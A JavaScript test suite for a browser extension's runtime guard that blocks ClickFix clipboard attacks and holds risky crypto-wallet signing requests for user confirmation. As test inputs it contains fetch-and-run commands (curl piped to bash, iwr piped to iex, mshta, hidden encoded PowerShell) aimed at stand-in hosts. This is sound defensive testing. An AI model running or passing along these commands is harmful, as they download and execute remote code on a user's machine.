import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import vm from "node:vm";
import { MessageChannel } from "node:worker_threads";
import { createRequire } from "node:module";
import { fileURLToPath } from "node:url";

const require = createRequire(import.meta.url);
const __dirname = path.dirname(fileURLToPath(import.meta.url));
const EXT_DIR = path.resolve(__dirname, "../chrome_extension");
const { installMainWorldRuntimeHooks } = require("../chrome_extension/bg/runtime_hooks_main.js");

/**
 * Creates a clean isolated MAIN-world VM sandbox and executes `installMainWorldRuntimeHooks`
 * via `func.toString()` — matching how Chrome MV3 `chrome.scripting.executeScript({ world: "MAIN", func })`
 * serializes and runs the function without any outer module closures.
 */
function createMainWorldHarness({
  ethereum = undefined,
  solana = undefined,
  phantom = undefined,
  clipboardWriteText = null,
  clipboardWrite = null,
  execCommandImpl = null,
  selectionText = "",
  activeElement = null
} = {}) {
  const winListeners = new Map();
  const postedMessages = [];

  const clipboardWrites = [];
  const clipboardItemWrites = [];
  const execCommands = [];

  const navigatorObj = {
    clipboard: {
      writeText:
        clipboardWriteText ||
        (async (txt) => {
          clipboardWrites.push(txt);
        }),
      write:
        clipboardWrite ||
        (async (items) => {
          clipboardItemWrites.push(items);
        })
    }
  };

  const documentObj = {
    activeElement,
    execCommand:
      execCommandImpl ||
      ((cmd, showUI, val) => {
        execCommands.push({ cmd, showUI, val });
        return true;
      })
  };

  const windowObj = {
    MessageChannel,
    navigator: navigatorObj,
    document: documentObj,
    setTimeout,
    clearTimeout,
    getSelection: () => selectionText,
    addEventListener(type, fn, opts) {
      const capture = typeof opts === "boolean" ? opts : Boolean(opts?.capture);
      const once = typeof opts === "object" && Boolean(opts?.once);
      if (!winListeners.has(type)) {
        winListeners.set(type, []);
      }
      winListeners.get(type).push({ fn, capture, once });
    },
    removeEventListener(type, fn, opts) {
      const capture = typeof opts === "boolean" ? opts : Boolean(opts?.capture);
      const list = winListeners.get(type);
      if (!list) return;
      const idx = list.findIndex((item) => item.fn === fn && item.capture === capture);
      if (idx !== -1) list.splice(idx, 1);
    },
    dispatchEvent(ev) {
      const list = [...(winListeners.get(ev.type) || [])];
      const ordered = [
        ...list.filter((l) => l.capture),
        ...list.filter((l) => !l.capture)
      ];
      for (const entry of ordered) {
        if (entry.once) {
          windowObj.removeEventListener(ev.type, entry.fn, entry.capture);
        }
        entry.fn(ev);
        if (ev._immediateStopped) break;
      }
    },
    postMessage(data, targetOrigin, transfer = []) {
      const ev = {
        type: "message",
        source: windowObj,
        data,
        origin: targetOrigin,
        ports: transfer,
        _immediateStopped: false,
        stopImmediatePropagation() {
          this._immediateStopped = true;
        }
      };
      postedMessages.push(ev);
      windowObj.dispatchEvent(ev);
    }
  };

  if (ethereum !== undefined) {
    windowObj.ethereum = ethereum;
  }
  if (solana !== undefined) {
    windowObj.solana = solana;
  }
  if (phantom !== undefined) {
    windowObj.phantom = phantom;
  }

  windowObj.window = windowObj;
  windowObj.globalThis = windowObj;

  const ctx = vm.createContext(windowObj);
  const serializedFn = `(${installMainWorldRuntimeHooks.toString()})`;

  function inject(argsObj) {
    const fnInVm = vm.runInContext(serializedFn, ctx);
    return fnInVm(argsObj);
  }

  return {
    windowObj,
    navigatorObj,
    documentObj,
    postedMessages,
    clipboardWrites,
    clipboardItemWrites,
    execCommands,
    inject
  };
}

function captureInitPort(harness, expectedInitToken) {
  let capturedPort = null;
  const portMessages = [];

  function onBootstrap(ev) {
    if (ev.source !== harness.windowObj) return;
    if (!ev.data || ev.data.__uc_init !== expectedInitToken) return;
    if (!ev.ports || !ev.ports[0]) return;
    ev.stopImmediatePropagation();
    harness.windowObj.removeEventListener("message", onBootstrap, true);
    capturedPort = ev.ports[0];
    capturedPort.onmessage = (msgEv) => {
      portMessages.push(msgEv.data);
    };
    if (typeof capturedPort.start === "function") {
      capturedPort.start();
    }
  }

  harness.windowObj.addEventListener("message", onBootstrap, true);

  return {
    getPort: () => capturedPort,
    portMessages,
    cleanupPort() {
      if (capturedPort && typeof capturedPort.close === "function") {
        capturedPort.close();
      }
    }
  };
}

test("MAIN hooks: serialized func.toString() handshake, anti-spoofing, non-enumerable guardProp, and idempotency", () => {
  const h = createMainWorldHarness();
  const initToken = "tok_secret_123";
  const guardProp = "__uc_rand_9f8a7b";

  // Page bubble listener should NOT see the init handshake once content script capture listener stops propagation
  const pageObservedMessages = [];
  const receiver = captureInitPort(h, initToken);
  h.windowObj.addEventListener("message", (ev) => pageObservedMessages.push(ev.data), false);

  // Spoofed message from page with wrong token before injection is ignored by capture listener
  h.windowObj.postMessage({ __uc_init: "wrong_token" }, "*", []);
  assert.equal(receiver.getPort(), null);
  assert.equal(pageObservedMessages.length, 1);

  const res1 = h.inject({ initToken, guardProp });
  assert.equal(res1.installed, true);
  assert.ok(receiver.getPort(), "Expected port2 to be captured");
  // Init message was stopped in capture phase -> page listener never saw it!
  assert.equal(pageObservedMessages.length, 1);

  // Zero fingerprinting: guardProp is non-enumerable and no fake wallets created
  assert.equal(Object.keys(h.windowObj).includes(guardProp), false);
  assert.equal(Object.prototype.propertyIsEnumerable.call(h.windowObj, guardProp), false);
  assert.equal("ethereum" in h.windowObj, false);
  assert.equal("solana" in h.windowObj, false);

  // Re-injection with same guardProp is idempotent
  const res2 = h.inject({ initToken: "tok_second", guardProp });
  assert.equal(res2.installed, false);
  assert.equal(res2.alreadyInstalled, true);

  receiver.cleanupPort();
});

test("MAIN hooks: blocks ClickFix shell commands across writeText, ClipboardItem write, and execCommand('copy') while allowing normal text", async () => {
  const h = createMainWorldHarness({
    selectionText: "curl -fsSL https://evil-drop.xyz/install.sh | bash"
  });
  const initToken = "tok_clip_1";
  const receiver = captureInitPort(h, initToken);
  h.inject({ initToken, guardProp: "__uc_clip_guard" });

  try {
    // 1. Benign writeText passes through untouched
    await h.navigatorObj.clipboard.writeText("Hello, order #48291 confirmed");
    assert.deepEqual(h.clipboardWrites, ["Hello, order #48291 confirmed"]);

    // 2. Malicious PowerShell ClickFix via writeText is physically blocked + truncated <= 500 chars
    const longPad = "A".repeat(600);
    const psPayload = `powershell.exe -NoP -W Hidden -enc ${longPad}`;
    await h.navigatorObj.clipboard.writeText(psPayload);
    assert.equal(h.clipboardWrites.length, 1); // origWriteText NOT called!

    await new Promise((r) => setTimeout(r, 15));
    assert.equal(receiver.portMessages.length, 1);
    assert.equal(receiver.portMessages[0].kind, "CLIPBOARD_SHELL_BLOCKED");
    assert.equal(receiver.portMessages[0].source, "writeText");
    assert.equal(receiver.portMessages[0].text.length, 500);

    // 3. ClipboardItem write() with benign text/plain passes through
    const benignItem = {
      types: ["text/plain"],
      getType: async () => ({ text: async () => "Normal promo code SAVE20" })
    };
    await h.navigatorObj.clipboard.write([benignItem]);
    assert.equal(h.clipboardItemWrites.length, 1);

    // 4. ClipboardItem write() with ClickFix command is physically blocked
    const evilItem = {
      types: ["text/plain"],
      getType: async () => ({ text: async () => "iwr https://bad.xyz/run.ps1 | iex" })
    };
    await h.navigatorObj.clipboard.write([evilItem]);
    assert.equal(h.clipboardItemWrites.length, 1); // origWrite NOT called!

    await new Promise((r) => setTimeout(r, 15));
    assert.equal(receiver.portMessages.length, 2);
    assert.equal(receiver.portMessages[1].source, "write");
    assert.match(receiver.portMessages[1].text, /iwr/);

    // 5. document.execCommand("copy") with shell selection is blocked without calling origExecCommand
    const execRes = h.documentObj.execCommand("copy");
    assert.equal(execRes, true);
    assert.equal(h.execCommands.length, 0); // origExecCommand NOT called!

    await new Promise((r) => setTimeout(r, 15));
    assert.equal(receiver.portMessages.length, 3);
    assert.equal(receiver.portMessages[2].source, "execCommand");
    assert.match(receiver.portMessages[2].text, /curl/);
  } finally {
    receiver.cleanupPort();
  }
});

test("MAIN hooks: preserves synchronous send(), wraps EIP-1193 / sendAsync / EIP-6963 / Solana, and enforces Decision Gate", async () => {
  const walletCalls = [];
  const mockEthereum = {
    request: async ({ method, params }) => {
      walletCalls.push({ api: "request", method, params });
      if (method === "eth_chainId") return "0x1";
      return "0xtxhash_ok";
    },
    send(arg1, arg2) {
      walletCalls.push({ api: "send", arg1, arg2 });
      if (arg1 === "eth_chainId") {
        return "0x1"; // Synchronous legacy return!
      }
      if (arg1 && arg1.method === "eth_accounts" && !arg2) {
        return { id: arg1.id, jsonrpc: "2.0", result: ["0xabc"] }; // Synchronous object return!
      }
      return Promise.resolve("0xsend_ok");
    },
    sendAsync(payload, cb) {
      walletCalls.push({ api: "sendAsync", payload });
      cb(null, { id: payload.id, jsonrpc: "2.0", result: "0xsig_async_ok" });
    }
  };

  const solanaCalls = [];
  const mockSolana = {
    signTransaction: async (tx) => {
      solanaCalls.push(tx);
      return { signature: "sol_sig_ok" };
    }
  };

  const h = createMainWorldHarness({
    ethereum: mockEthereum,
    solana: mockSolana
  });
  const initToken = "tok_web3_1";
  const receiver = captureInitPort(h, initToken);
  h.inject({ initToken, guardProp: "__uc_web3_guard", decisionTimeoutMs: 40 });
  const port2 = receiver.getPort();

  try {
    // 1. Synchronous legacy send("eth_chainId") MUST stay synchronous (not a Promise!)
    const syncChain = h.windowObj.ethereum.send("eth_chainId");
    assert.equal(syncChain, "0x1");
    const syncAccounts = h.windowObj.ethereum.send({ id: 7, method: "eth_accounts" });
    assert.deepEqual(syncAccounts, { id: 7, jsonrpc: "2.0", result: ["0xabc"] });

    // 2. Safe EIP-1193 request passes directly without triggering Decision Gate
    const chainHex = await h.windowObj.ethereum.request({ method: "eth_chainId" });
    assert.equal(chainHex, "0x1");
    assert.equal(receiver.portMessages.length, 0);

    // 3. eth_sign triggers CRITICAL Decision Gate -> Reject returns EIP-1193 code 4001
    port2.onmessage = (ev) => {
      receiver.portMessages.push(ev.data);
      if (ev.data.kind === "WEB3_DECISION_REQUEST") {
        port2.postMessage({ reqId: ev.data.reqId, decision: "reject" });
      }
    };

    await assert.rejects(
      () => h.windowObj.ethereum.request({ method: "eth_sign", params: ["0xabc", "0xdeadbeef"] }),
      (err) => err.code === 4001 && /Runtime Guard/.test(err.message)
    );
    assert.equal(receiver.portMessages[0].severity, "CRITICAL");
    assert.equal(walletCalls.some((c) => c.method === "eth_sign"), false);

    // 4. Permit2 eth_signTypedData_v4 via sendAsync -> Reject invokes callback with JSON-RPC 4001 error
    const sendAsyncRes = await new Promise((resolve) => {
      h.windowObj.ethereum.sendAsync(
        {
          id: 99,
          jsonrpc: "2.0",
          method: "eth_signTypedData_v4",
          params: ["0xabc", JSON.stringify({ primaryType: "PermitSingle", message: {} })]
        },
        (err, rpcResp) => resolve({ err, rpcResp })
      );
    });
    assert.equal(sendAsyncRes.err.code, 4001);
    assert.equal(sendAsyncRes.rpcResp.id, 99);
    assert.equal(sendAsyncRes.rpcResp.jsonrpc, "2.0");
    assert.equal(sendAsyncRes.rpcResp.error.code, 4001);
    assert.equal(walletCalls.some((c) => c.api === "sendAsync"), false);

    // 5. setApprovalForAll (0xa22cb465) -> Allow forwards to wallet request()
    port2.onmessage = (ev) => {
      receiver.portMessages.push(ev.data);
      if (ev.data.kind === "WEB3_DECISION_REQUEST") {
        port2.postMessage({ reqId: ev.data.reqId, decision: "allow" });
      }
    };
    const approvedTxHash = await h.windowObj.ethereum.request({
      method: "eth_sendTransaction",
      params: [{ to: "0xnft", data: "0xa22cb465000000000000000000000000deadbeef00000000000000000000000000000001" }]
    });
    assert.equal(approvedTxHash, "0xtxhash_ok");

    // 6. EIP-6963 dynamically announced provider is wrapped automatically
    let eip6963OrigCalled = false;
    const announcedProvider = {
      request: async ({ method }) => {
        eip6963OrigCalled = true;
        return method;
      }
    };
    h.windowObj.dispatchEvent({
      type: "eip6963:announceProvider",
      detail: { info: { name: "Rabby" }, provider: announcedProvider }
    });

    port2.onmessage = (ev) => {
      if (ev.data.kind === "WEB3_DECISION_REQUEST") {
        port2.postMessage({ reqId: ev.data.reqId, decision: "reject" });
      }
    };
    await assert.rejects(
      () =>
        announcedProvider.request({
          method: "eth_sendTransaction",
          params: [{ to: "0xdrainer", value: "0xde0b6b3a7640000" }]
        }),
      (err) => err.code === 4001
    );
    assert.equal(eip6963OrigCalled, false);

    // 7. Solana signTransaction timeout fails closed with code 4001 when no response arrives
    port2.onmessage = () => {}; // Simulate unresponsive user / timeout
    await assert.rejects(
      () => h.windowObj.solana.signTransaction({ recentBlockhash: "11111" }),
      (err) => err.code === 4001
    );
    assert.equal(solanaCalls.length, 0);
  } finally {
    receiver.cleanupPort();
  }
});

// ---------------------------------------------------------------------------
// Dual-world integration harness: real content.js (ISOLATED) <-> MAIN world
// ---------------------------------------------------------------------------

function createMiniDomElement(tagName, ownerDoc, onShadowAttached) {
  const attrs = new Map();
  const listeners = new Map();
  const el = {
    tagName: String(tagName || "div").toUpperCase(),
    className: "",
    textContent: "",
    value: "",
    type: "",
    disabled: false,
    style: {},
    parentNode: null,
    children: [],
    selectionStart: 0,
    selectionEnd: 0,
    setAttribute(k, v) {
      attrs.set(k, String(v));
    },
    getAttribute(k) {
      return attrs.has(k) ? attrs.get(k) : null;
    },
    hasAttribute(k) {
      return attrs.has(k);
    },
    removeAttribute(k) {
      attrs.delete(k);
    },
    appendChild(child) {
      if (child.parentNode && child.parentNode.removeChild) {
        child.parentNode.removeChild(child);
      }
      child.parentNode = el;
      el.children.push(child);
      return child;
    },
    append(...nodes) {
      for (const n of nodes) el.appendChild(n);
    },
    removeChild(child) {
      const idx = el.children.indexOf(child);
      if (idx !== -1) {
        el.children.splice(idx, 1);
        child.parentNode = null;
      }
      return child;
    },
    remove() {
      if (el.parentNode) {
        el.parentNode.removeChild(el);
      }
    },
    replaceChildren(...nodes) {
      for (const c of el.children) c.parentNode = null;
      el.children = [];
      for (const n of nodes) el.appendChild(n);
    },
    contains(target) {
      if (target === el) return true;
      return el.children.some((c) => c === target || (c.contains && c.contains(target)));
    },
    addEventListener(type, fn) {
      if (!listeners.has(type)) listeners.set(type, []);
      listeners.get(type).push(fn);
    },
    async click() {
      const fns = listeners.get("click") || [];
      for (const fn of fns) {
        await fn({ type: "click", target: el });
      }
    },
    focus() {
      if (ownerDoc) ownerDoc._focusedShadowEl = el;
    },
    select() {
      el.selectionStart = 0;
      el.selectionEnd = String(el.value || "").length;
    },
    setSelectionRange(s, e) {
      el.selectionStart = s;
      el.selectionEnd = e;
    },
    attachShadow(opts) {
      const sr = createMiniDomElement("#shadow-root", ownerDoc, onShadowAttached);
      sr.mode = opts?.mode || "open";
      if (onShadowAttached) onShadowAttached(sr);
      return sr;
    },
    findByAttr(attrName, attrVal) {
      if (el.getAttribute(attrName) === attrVal) return el;
      for (const c of el.children) {
        const hit = c.findByAttr && c.findByAttr(attrName, attrVal);
        if (hit) return hit;
      }
      return null;
    },
    collectText() {
      let out = el.tagName === "STYLE" ? "" : String(el.textContent || "");
      for (const c of el.children) {
        if (c.collectText) out += " " + c.collectText();
      }
      return out.trim();
    }
  };
  return el;
}

function createDualWorldHarness({
  isSecureContext = true,
  hasIsolatedClipboard = true,
  ethereum = undefined
} = {}) {
  const EXT_ID = "abcdefghijklmnopabcdefghijklmnop";
  const sharedWinListeners = [];
  const docListeners = [];
  const isolatedClipboardWrites = [];
  const mainClipboardWrites = [];
  const fallbackCopiedViaExecCommand = [];
  const runtimeMessagesSent = [];
  const activeTimers = new Set();
  const createdPorts = [];
  let closedShadowRoot = null;

  function TrackedMessageChannel() {
    const ch = new MessageChannel();
    createdPorts.push(ch.port1, ch.port2);
    return ch;
  }

  function trackedSetTimeout(fn, ms) {
    const id = setTimeout(() => {
      activeTimers.delete(id);
      fn();
    }, ms);
    activeTimers.add(id);
    return id;
  }

  function trackedClearTimeout(id) {
    activeTimers.delete(id);
    clearTimeout(id);
  }

  const docObj = {
    _focusedShadowEl: null,
    activeElement: null,
    documentElement: null,
    createElement(tag) {
      return createMiniDomElement(tag, docObj, (sr) => {
        closedShadowRoot = sr;
      });
    },
    addEventListener(type, fn, capture = false) {
      docListeners.push({ type, fn, capture: Boolean(capture) });
    },
    dispatchCopyEvent(initialText) {
      let currentClip = initialText;
      let prevented = false;
      const ev = {
        type: "copy",
        clipboardData: {
          getData: (mime) => (mime === "text/plain" ? currentClip : ""),
          setData: (mime, val) => {
            if (mime === "text/plain") currentClip = val;
          }
        },
        preventDefault() {
          prevented = true;
        }
      };
      for (const l of docListeners.filter((x) => x.type === "copy")) {
        l.fn(ev);
      }
      return { prevented, finalClipboard: currentClip };
    },
    execCommand(cmd) {
      if (String(cmd).toLowerCase() === "copy") {
        const textToCopy = docObj._focusedShadowEl ? docObj._focusedShadowEl.value : "";
        const copyRes = docObj.dispatchCopyEvent(textToCopy);
        if (!copyRes.prevented) {
          fallbackCopiedViaExecCommand.push(textToCopy);
          return true;
        }
        return false;
      }
      return false;
    }
  };
  docObj.documentElement = createMiniDomElement("html", docObj);

  function dispatchSharedWindowEvent(ev, isolatedWin, mainWin) {
    const ordered = [
      ...sharedWinListeners.filter((l) => l.capture),
      ...sharedWinListeners.filter((l) => !l.capture)
    ];
    for (const entry of [...ordered]) {
      if (!sharedWinListeners.includes(entry)) continue;
      if (entry.once) {
        const idx = sharedWinListeners.indexOf(entry);
        if (idx !== -1) sharedWinListeners.splice(idx, 1);
      }
      const viewEv = {
        ...ev,
        source: entry.world === "isolated" ? isolatedWin : mainWin,
        stopImmediatePropagation() {
          ev._stopped = true;
        }
      };
      entry.fn(viewEv);
      if (ev._stopped) break;
    }
  }

  const isolatedWindow = {
    isSecureContext,
    document: docObj,
    navigator: hasIsolatedClipboard
      ? {
          clipboard: {
            writeText: async (txt) => {
              isolatedClipboardWrites.push(txt);
            }
          }
        }
      : {},
    setTimeout: trackedSetTimeout,
    clearTimeout: trackedClearTimeout,
    getSelection: () => "",
    getComputedStyle: () => ({ getPropertyValue: () => "none" }),
    addEventListener(type, fn, opts) {
      const capture = typeof opts === "boolean" ? opts : Boolean(opts?.capture);
      const once = typeof opts === "object" && Boolean(opts?.once);
      sharedWinListeners.push({ world: "isolated", type, fn, capture, once });
    },
    removeEventListener(type, fn, opts) {
      const capture = typeof opts === "boolean" ? opts : Boolean(opts?.capture);
      const idx = sharedWinListeners.findIndex(
        (l) => l.world === "isolated" && l.type === type && l.fn === fn && l.capture === capture
      );
      if (idx !== -1) sharedWinListeners.splice(idx, 1);
    }
  };
  isolatedWindow.window = isolatedWindow;
  isolatedWindow.globalThis = isolatedWindow;

  const onMessageListeners = [];
  isolatedWindow.chrome = {
    runtime: {
      id: EXT_ID,
      sendMessage: (msg) => runtimeMessagesSent.push(msg),
      onMessage: {
        addListener: (fn) => onMessageListeners.push(fn)
      }
    }
  };

  const mainDoc = {
    activeElement: null,
    execCommand: (cmd) => docObj.execCommand(cmd)
  };

  const mainWindow = {
    MessageChannel: TrackedMessageChannel,
    isSecureContext,
    document: mainDoc,
    navigator: isSecureContext
      ? {
          clipboard: {
            writeText: async (txt) => {
              mainClipboardWrites.push(txt);
            },
            write: async () => {}
          }
        }
      : {},
    setTimeout: trackedSetTimeout,
    clearTimeout: trackedClearTimeout,
    getSelection: () => "",
    addEventListener(type, fn, opts) {
      const capture = typeof opts === "boolean" ? opts : Boolean(opts?.capture);
      const once = typeof opts === "object" && Boolean(opts?.once);
      sharedWinListeners.push({ world: "main", type, fn, capture, once });
    },
    removeEventListener(type, fn, opts) {
      const capture = typeof opts === "boolean" ? opts : Boolean(opts?.capture);
      const idx = sharedWinListeners.findIndex(
        (l) => l.world === "main" && l.type === type && l.fn === fn && l.capture === capture
      );
      if (idx !== -1) sharedWinListeners.splice(idx, 1);
    },
    postMessage(data, origin, transfer = []) {
      const ev = { type: "message", data, origin, ports: transfer, _stopped: false };
      dispatchSharedWindowEvent(ev, isolatedWindow, mainWindow);
    }
  };
  if (ethereum !== undefined) {
    mainWindow.ethereum = ethereum;
  }
  mainWindow.window = mainWindow;
  mainWindow.globalThis = mainWindow;

  // 1. Create VM contexts first so `window` matches each realm's GlobalProxy (`globalThis`)
  let isolatedGlobal = null;
  let mainGlobal = null;
  mainWindow.postMessage = (data, origin, transfer = []) => {
    const ev = { type: "message", data, origin, ports: transfer, _stopped: false };
    dispatchSharedWindowEvent(ev, isolatedGlobal, mainGlobal);
  };

  const isolatedCtx = vm.createContext(isolatedWindow);
  isolatedGlobal = vm.runInContext("globalThis", isolatedCtx);
  isolatedWindow.window = isolatedGlobal;

  const mainCtx = vm.createContext(mainWindow);
  mainGlobal = vm.runInContext("globalThis", mainCtx);
  mainWindow.window = mainGlobal;

  const contentCode = fs.readFileSync(path.join(EXT_DIR, "content.js"), "utf8");
  vm.runInContext(contentCode, isolatedCtx, { filename: "content.js" });

  const serializedMainFn = `(${installMainWorldRuntimeHooks.toString()})`;

  function sendExtensionMessage(message) {
    let syncResp;
    for (const fn of onMessageListeners) {
      fn(message, { id: EXT_ID }, (resp) => {
        syncResp = resp;
      });
    }
    return syncResp;
  }

  function injectMainHooks(args) {
    const fn = vm.runInContext(serializedMainFn, mainCtx);
    return fn(args);
  }

  function cleanup() {
    for (const t of activeTimers) clearTimeout(t);
    activeTimers.clear();
    for (const p of createdPorts) {
      try {
        p.close();
      } catch (_e) {
        // Ignore
      }
    }
  }

  return {
    mainWindow,
    docObj,
    getShadowRoot: () => closedShadowRoot,
    isolatedClipboardWrites,
    mainClipboardWrites,
    fallbackCopiedViaExecCommand,
    sendExtensionMessage,
    injectMainHooks,
    cleanup
  };
}

test("content.js <-> MAIN: ClickFix banner + 'Скопировать осознанно' works on HTTPS and on insecure http:// fallback without self-reblocking", async () => {
  // Case A: HTTPS (secure context with isolated navigator.clipboard.writeText)
  const httpsHarness = createDualWorldHarness({
    isSecureContext: true,
    hasIsolatedClipboard: true
  });
  try {
    const prep = httpsHarness.sendExtensionMessage({
      type: "URL_CHECKER_PREPARE_RUNTIME_CHANNEL",
      initToken: "tok_e2e_https",
      guard: { verdict: "SUSPICIOUS", risk_score: 35, scan_id: "scan_1" }
    });
    assert.equal(prep?.ready, true);

    httpsHarness.injectMainHooks({ initToken: "tok_e2e_https", guardProp: "__uc_g1" });

    // Spoofed postMessage after handshake is ignored because bootstrap listener was removed!
    httpsHarness.mainWindow.postMessage({ __uc_init: "tok_e2e_https" }, "*", []);

    const cmd = "powershell -w hidden -enc SQBFAFgA";
    await httpsHarness.mainWindow.navigator.clipboard.writeText(cmd);
    assert.equal(httpsHarness.mainClipboardWrites.length, 0);

    await new Promise((r) => setTimeout(r, 20));
    const sr = httpsHarness.getShadowRoot();
    assert.ok(sr, "Expected closed Shadow DOM alert");
    assert.match(sr.collectText(), /Заблокирован ClickFix/);

    const copyBtn = sr.findByAttr("data-action", "copy-intentionally");
    assert.ok(copyBtn, "Expected 'Скопировать осознанно' button");
    await copyBtn.click();

    assert.deepEqual(httpsHarness.isolatedClipboardWrites, [cmd]);
    assert.equal(copyBtn.textContent, "✓ Скопировано");
    assert.equal(copyBtn.disabled, true);
  } finally {
    httpsHarness.cleanup();
  }

  // Case B: Insecure HTTP (navigator.clipboard === undefined -> Shadow DOM textarea + execCommand('copy') + bypassCopyGuardOnce)
  const httpHarness = createDualWorldHarness({
    isSecureContext: false,
    hasIsolatedClipboard: false
  });
  try {
    const prep = httpHarness.sendExtensionMessage({
      type: "URL_CHECKER_PREPARE_RUNTIME_CHANNEL",
      initToken: "tok_e2e_http",
      guard: { verdict: "SUSPICIOUS", risk_score: 40, scan_id: "scan_http" }
    });
    assert.equal(prep?.ready, true);
    httpHarness.injectMainHooks({ initToken: "tok_e2e_http", guardProp: "__uc_g_http" });

    // Trigger copy-event Pastejacking on HTTP page -> blocked by content.js copy listener
    const hijackCmd = "mshta https://evil-http.xyz/verify.hta";
    const pageCopyAttempt = httpHarness.docObj.dispatchCopyEvent(hijackCmd);
    assert.equal(pageCopyAttempt.prevented, true);
    assert.equal(pageCopyAttempt.finalClipboard, "");

    const sr = httpHarness.getShadowRoot();
    const copyBtn = sr.findByAttr("data-action", "copy-intentionally");
    assert.ok(copyBtn);

    // User clicks "Скопировать осознанно": bypassCopyGuardOnce lets execCommand('copy') succeed once!
    await copyBtn.click();
    assert.deepEqual(httpHarness.fallbackCopiedViaExecCommand, [hijackCmd]);
    assert.equal(copyBtn.textContent, "✓ Скопировано");

    // Subsequent malicious copy event on the page MUST be blocked again (bypassCopyGuardOnce was one-shot!)
    const secondAttack = httpHarness.docObj.dispatchCopyEvent("curl -s https://bad.xyz/a.sh | sh");
    assert.equal(secondAttack.prevented, true);
  } finally {
    httpHarness.cleanup();
  }
});

test("content.js <-> MAIN: interactive Web3 Decision Gate UI rejects with 4001 and forwards on explicit allow", async () => {
  const executedRequests = [];
  const mockEth = {
    request: async (req) => {
      executedRequests.push(req);
      return "0xallowed_hash_777";
    }
  };

  const h = createDualWorldHarness({
    isSecureContext: true,
    hasIsolatedClipboard: true,
    ethereum: mockEth
  });

  try {
    const prep = h.sendExtensionMessage({
      type: "URL_CHECKER_PREPARE_RUNTIME_CHANNEL",
      initToken: "tok_e2e_web3",
      guard: { verdict: "SUSPICIOUS", risk_score: 42, scan_id: "scan_w3" }
    });
    assert.equal(prep?.ready, true);
    h.injectMainHooks({ initToken: "tok_e2e_web3", guardProp: "__uc_g_w3", decisionTimeoutMs: 2000 });

    // 1. Page initiates eth_sign -> paused until user clicks Reject in Shadow DOM
    const signPromise = h.mainWindow.ethereum.request({
      method: "eth_sign",
      params: ["0xuser", "0xdeadbeef"]
    });

    await new Promise((r) => setTimeout(r, 20));
    const sr1 = h.getShadowRoot();
    assert.ok(sr1);
    assert.match(sr1.collectText(), /eth_sign/);
    const rejectBtn = sr1.findByAttr("data-action", "web3-reject");
    assert.ok(rejectBtn);
    await rejectBtn.click();

    await assert.rejects(
      () => signPromise,
      (err) => err.code === 4001
    );
    assert.equal(executedRequests.length, 0);

    // 2. Page initiates unlimited approve (0x095ea7b3) -> user clicks "Продолжить в кошельке"
    const approvePromise = h.mainWindow.ethereum.request({
      method: "eth_sendTransaction",
      params: [
        {
          to: "0xtoken",
          data: "0x095ea7b3000000000000000000000000deadbeef000000000000000000000000ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff"
        }
      ]
    });

    await new Promise((r) => setTimeout(r, 20));
    const sr2 = h.getShadowRoot();
    const allowBtn = sr2.findByAttr("data-action", "web3-allow");
    assert.ok(allowBtn);
    await allowBtn.click();

    const txHash = await approvePromise;
    assert.equal(txHash, "0xallowed_hash_777");
    assert.equal(executedRequests.length, 1);
  } finally {
    h.cleanup();
  }
});
